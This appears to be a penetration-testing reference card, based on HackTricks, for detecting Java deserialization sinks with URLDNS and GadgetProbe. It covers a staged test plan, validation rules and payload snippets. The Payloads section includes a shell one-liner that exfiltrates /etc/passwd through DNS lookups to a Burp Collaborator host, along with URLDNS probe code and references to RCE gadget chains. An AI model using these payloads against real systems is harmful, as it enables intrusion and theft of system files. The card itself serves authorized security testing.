# Java URLDNS Deserialization Detection & GadgetProbe

`pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/java-dns-deserialization-and-gadgetprobe.md)

> Detect Java native-deserialization sinks and fingerprint the target classpath out-of-band: a dependency-free URLDNS gadget triggers a DNS lookup on deserialize, and GadgetProbe extends it to test for specific gadget classes before attempting a full RCE chain.

## Fire when you see (fingerprints)
- Java serialization magic bytes in requests/responses: hex AC ED 00 05 or base64 prefix rO0AB
- Serialized blobs in cookies, hidden form fields, Authorization/ViewState-like params, RMI/JMX/custom TCP framing
- App built on Java that calls ObjectInputStream.readObject on attacker-reachable data
- Content-Type application/x-java-serialized-object


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* point at a concrete fingerprint — serialization magic bytes `AC ED 00 05` (hex) / `rO0AB` (base64), `Content-Type: application/x-java-serialized-object`, or a serialized blob in a cookie / hidden field / Authorization-or-ViewState-like param / RMI-JMX-custom-TCP framing · *expect:* ≥1 attacker-reachable insertion point carrying a native Java serialized stream · *→* pass: P1 · fail: no native-deser surface — stop (if blob is Hessian/AMF or `javax.faces.ViewState`, jump to those sibling cards).
- [P0.2] establish controlled session if the blob is auth/session-scoped (your own cookie/token only); proxy on; stand up a fresh Collaborator/OAST host; capture a clean baseline of the candidate request.

**P1 · Surface mapping**
- [P1.1] enumerate every insertion point carrying serialized data: cookies, hidden form fields, Authorization/ViewState-like params, custom headers, RMI/JMX/custom-TCP framing — one line per distinct sink.
- [P1.2] record the decode/transport wrapper on each (raw bytes · base64 · base64+URL-enc · gzip) — the layer order dictates the payload-processor chain in P2/P3.

**P2 · Detection probes**
- [P2.1] *trigger:* an insertion point with a serialized blob · *do:* replace with a ysoserial URLDNS payload (HashMap<URL,String> key, cached hashCode reset to -1 — see Payloads) carrying a unique OAST hostname · *expect:* DNS callback = stream deserialized far enough to hash the key · *→* pass: P3 · fail: next probe (no callback is ambiguous — absent egress / filter / cache, not proof of absence).
- [P2.2] *do:* run Java Deserialization Scanner passive over proxied traffic · *expect:* passive flag on serialization magic bytes = confirmed serialization data path · *→* corroborates P1 surface; never cite alone as a finding.
- [P2.3] *trigger:* DNS egress appears blocked · *do:* Deserialization Scanner active Manual Testing — single-shot sleep / CPU-delay check on the insertion point · *expect:* measurable timing delta vs baseline · *→* pass: P3 · floor: one low-volume probe only — never a timing sweep or graph-size bomb (DoS).

**P3 · Confirmation**
- [P3.1] *do:* GadgetProbe differential control sequence — (a) plain URLDNS validates the insertion point, (b) probe `java.lang.String` as known-positive, (c) probe a randomized nonexistent FQCN as known-negative; fresh OAST name each repeat · *expect:* positive controls call back AND negative does not = insertion point + Java-deser path + DNS egress confirmed and the class oracle is trustworthy · *→* pass: P4.
- [P3.2] *do:* in Intruder select the complete serialized value, class names as the payload list, add the `ClassName to GadgetProbe` payload processor BEFORE Base64/URL-encode transport processors (see Payloads) · *expect:* GadgetProbe tab records positive class names = deterministic classpath oracle established · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* enumerate third-party gadget-bearing classes via GadgetProbe wordlists (only after P3.1 controls pass) · *expect:* positive hits (e.g. commons-collections `InvokerTransformer`, etc.) · *→* pass: P4.2 · floor: read-only class-resolution oracle — no command execution yet.
- [P4.2] *do:* `Copy Detect Library Wordlist` / `Detect Library Versions` to fold positive+negative markers into version ranges; cross-check the JDK+dependency matrix (Gadgecy if JARs/`pom.xml` recovered from bundles or disk) · *expect:* a specific lib+version where a known chain is experimentally viable — not merely "class present" · *→* pass: P4.3 · note: one class hit ≠ viable chain (the 46-chains / 244-JDK study).
- [P4.3] *do:* OPERATOR-FIRES — one benign RCE proof via the selected ysoserial chain, command = `nslookup <uniq>.oast` or `id` echoed to OAST, nothing else · *expect:* OAST callback / benign output = demonstrated RCE · *→* pass: P5 · floor: operator approval mandatory; benign non-destructive command only; one proof then STOP; never touch files/processes/data.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* blind RCE (no response output) · *do:* DNS-label exfil of one benign marker (hex-encode `id`/hostname into 31-byte chunks, resolve each — see Payloads) · *expect:* one record proving read capability · floor: stop at one-record proof, never bulk or third-party-PII exfil.
- [P5.2] chain: confirmed RCE → servlet-filter in-memory persistence (Related: java-servlet-filter-memory-shells) as impact narrative only — pivot when RCE lands on Tomcat/Jetty; do NOT register a shell on a live third-party host.
- [P5.3] chain: if the sink is actually non-native, re-route to Hessian/AMF or JSF ViewState cards per their fingerprints; JEP 290/415 filter suppressing the callback is blocked-by-control, record in P7.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline request, URLDNS-modified request, the single changed variable (the blob), OAST DNS log with timestamp + unique hostname, GadgetProbe tab positives, Scanner output, P4.3 benign-command callback, raw req/resp, HAR/screenshot; run the 8-gate; severity = demonstrated ceiling — URLDNS-only = *deserialization-proven* (not RCE), GadgetProbe-only = *classpath-fingerprint*, RCE only if P4.3 benign exec landed.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (JEP 290/415 filter, egress block, and cache-ambiguous no-callbacks are all first-class refutations) + evidence ref to this card's `## Live results` and engagement memory.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** the GadgetProbe differential control sequence, fresh OAST name per repeat — (a) a plain `URLDNS` payload with a unique OAST hostname validates the insertion point → DNS callback = the stream deserialized far enough to hash the key (reachability); (b) probe `java.lang.String` as known-POSITIVE → callback; (c) probe a randomized nonexistent FQCN as known-NEGATIVE → NO callback. Positive controls fire AND the negative does not = insertion point + Java-deser path + DNS egress confirmed and the class-resolution oracle is trustworthy. A single missing interaction is never a negative.
- **Success shapes:** URLDNS DNS callback (reachability, gadget-independent); GadgetProbe positive class-name callbacks for third-party gadget libs (e.g. commons-collections `InvokerTransformer`); passive Scanner flag on magic bytes `AC ED 00 05`/`rO0AB` (corroboration only, never cited alone); active Scanner single-shot timing delta when DNS egress is blocked; transport variants (raw/base64/base64+URL/gzip) confirm identically with the `ClassName to GadgetProbe` processor ordered BEFORE Base64/URL-encode. No-callback is AMBIGUOUS (absent class, egress block, resolver cache, JEP-290/415 filter, incompatible metadata) — never a refutation from one shot.
- **Benign proof (floor):** URLDNS/GadgetProbe are read-only reachability/class-resolution oracles — no command exec at this rung; the active timing probe is ONE bounded low-volume request, never a timing sweep or graph-size bomb (DoS); a benign RCE proof (`id`/single OOB token) only under operator approval, one proof then STOP.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: by rung — URLDNS-only = deserialization-proven (reachability, not impact); GadgetProbe-only = classpath-fingerprint (`unreached` for impact); Critical ONLY if a benign exec chain landed under approval. A class hit ≠ viable chain (the 46-chains/244-JDK study) — band down, never up.
- **Fallback:** clean deterministic oracle (differential URLDNS/GadgetProbe callbacks — positive controls fire, negative does not).

**Dedup:** per-input · key = each insertion point carrying a native serialized stream (host + route-template + the cookie/field/param/header, or RMI/JMX/custom-TCP framing) reaching `readObject` is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Send a URLDNS payload (HashMap<URL,String> key) with a unique Collaborator hostname; a DNS callback proves the stream was deserialized far enough to hash the key
- Java Deserialization Scanner (Burp) passively flags serialization magic bytes; actively probes with sleep/CPU-delay/DNS checks
- GadgetProbe differential workflow: validate insertion point with plain URLDNS, probe known-positive (java.lang.String), probe known-negative (random class), only then enumerate third-party gadget classes
- Use fresh callback hostnames per test to avoid resolver-cache ambiguity


## Exploitation
- URLDNS: put a URL object as HashMap key; HashMap.readObject -> hash(key) -> URL.hashCode -> handler resolves host -> DNS query
- Reset cached hashCode field to -1 via reflection so the receiving JVM recomputes (requires --add-opens java.base/java.net=ALL-UNNAMED on Java 9+ for the generator)
- GadgetProbe: Javassist builds an empty class with target FQCN, serializes its Class object before the URL key in a LinkedHashMap; insertion order is an oracle for class resolvability
- Non-HTTP transport: use GadgetProbe as a library, writeObject the probe with protocol-specific framing
- DNS exfiltration after a real RCE chain lands: hex-encode command output into 31-byte chunks and resolve each as a DNS label


## Escalation
- URLDNS callback (proof of deserialization) -> GadgetProbe classpath fingerprint -> select viable ysoserial gadget chain -> RCE
- Correlate class hits with JDK + full dependency-version matrix (Gadgecy) to confirm a chain is actually viable
- DNS-label exfil channel for blind command output


## Bypasses
- URLDNS is dependency-free, bypassing the need for Commons Collections on the classpath for the detection step
- Note defenses: JEP 290 ObjectInputFilter (Java 9) and JEP 415 context filters (Java 17) can suppress the signal


## Payloads
```
String url="http://xxx.burpcollaborator.net"; HashMap<URL,String> ht=new HashMap<>(); URL u=new URL(null,url,silentHandler); ht.put(u,url); // then reflect hashCode field = -1
GadgetProbe gp=new GadgetProbe("oast.example"); Object probe=gp.getObject("org.apache.commons.collections.functors.InvokerTransformer");
(i=0;tar zcf - /etc/passwd | xxd -p -c 31 | while read line; do host $line.$i.<id>.burpcollaborator.net;i=$((i+1)); done)
```


## Tools
- ysoserial (URLDNS + full gadget chains)
- GadgetProbe (BishopFox, Burp Extender; Copy Detect Library Wordlist / Detect Library Versions)
- Java Deserialization Scanner (Burp App Store, passive+active)
- Javassist (used internally by GadgetProbe)
- Gadgecy (compare JAR hashes / pom.xml vs validated chain versions)
- host / xxd (DNS exfil)


## Notes
- A URLDNS/GadgetProbe callback proves deserialization and/or class RESOLVABILITY only - NOT that the class is Serializable or that a full RCE chain is exploitable
- No callback is ambiguous: could be absent class, DNS egress block, caching, serialization filters, or incompatible metadata - use multiple controlled probes
- URL.hashCode may not trigger DNS every invocation due to URL-object and resolver caching; the reset-to-minus-1 trick forces recomputation
- Only test active deserialization probes against authorized systems - they trigger real gadget side effects


## Diagrams to review (not in text)
- `../../images/intruder4 (1) (1).gif` — Animated GIF of the GadgetProbe Burp Intruder workflow; open to see the payload-processor ordering and results tab usage not fully restated in text
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/intruder4 (1) (1).gif
- `../../images/3-1.png` — Screenshot of Deserialization Scanner Manual Testing tab / insertion-point selection; procedural, aids reproduction
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/3-1.png
- `../../images/4.png` — Screenshot of Deserialization Scanner Exploiting tab (select gadget chain + command + Attack button); procedural
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/4.png


## Related
- ysoserial gadget chains
- JEP 290 / JEP 415 deserialization filtering
